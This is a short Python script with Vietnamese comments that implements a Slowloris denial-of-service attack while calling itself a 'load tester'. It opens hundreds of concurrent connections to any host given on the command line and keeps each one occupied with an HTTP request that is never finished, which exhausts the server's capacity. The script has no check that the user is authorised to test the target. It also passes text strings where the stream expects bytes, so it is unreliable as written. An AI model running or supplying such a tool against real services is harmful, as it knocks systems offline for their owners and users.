import argparse
import asyncio
import socket


class SlowlorisClient:
    def __init__(self, host, port, use_tls=False):
        self.host = host
        self.port = port
        self.use_tls = use_tls

    async def run(self, duration, header_interval):
        reader, writer = await asyncio.open_connection(
            self.host, self.port, ssl=self.use_tls
        )
        # Gửi request line + một phần header, không kết thúc
        writer.write(
            f"GET / HTTP/1.1\r\nHost: {self.host}\r\n"
            f"User-Agent: l7-load-tester\r\n"
        )
        await writer.drain()

        end = asyncio.get_event_loop().time() + duration
        i = 0
        while asyncio.get_event_loop().time() < end:
            try:
                writer.write(f"X-Header-{i}: keep-alive\r\n")
                await writer.drain()
            except Exception:
                break
            i += 1
            await asyncio.sleep(header_interval)

        # Không gửi \r\n cuối, giữ kết nối đến khi hết thời gian
        await asyncio.sleep(1)
        writer.close()
        try:
            await writer.wait_closed()
        except Exception:
            pass


async def main(args):
    tasks = [
        asyncio.create_task(
            SlowlorisClient(args.host, args.port, args.tls).run(
                args.duration, args.interval
            )
        )
        for _ in range(args.sockets)
    ]
    await asyncio.gather(*tasks, return_exceptions=True)
    print(f"Done. Sockets={args.sockets}, duration={args.duration}s")


def parse_args():
    p = argparse.ArgumentParser(description="Slowloris load tester")
    p.add_argument("--host", required=True)
    p.add_argument("--port", type=int, default=443)
    p.add_argument("--sockets", type=int, default=500)
    p.add_argument("--interval", type=int, default=5)
    p.add_argument("--duration", type=int, default=120)
    p.add_argument("--tls", action="store_true")
    return p.parse_args()


if __name__ == "__main__":
    asyncio.run(main(parse_args()))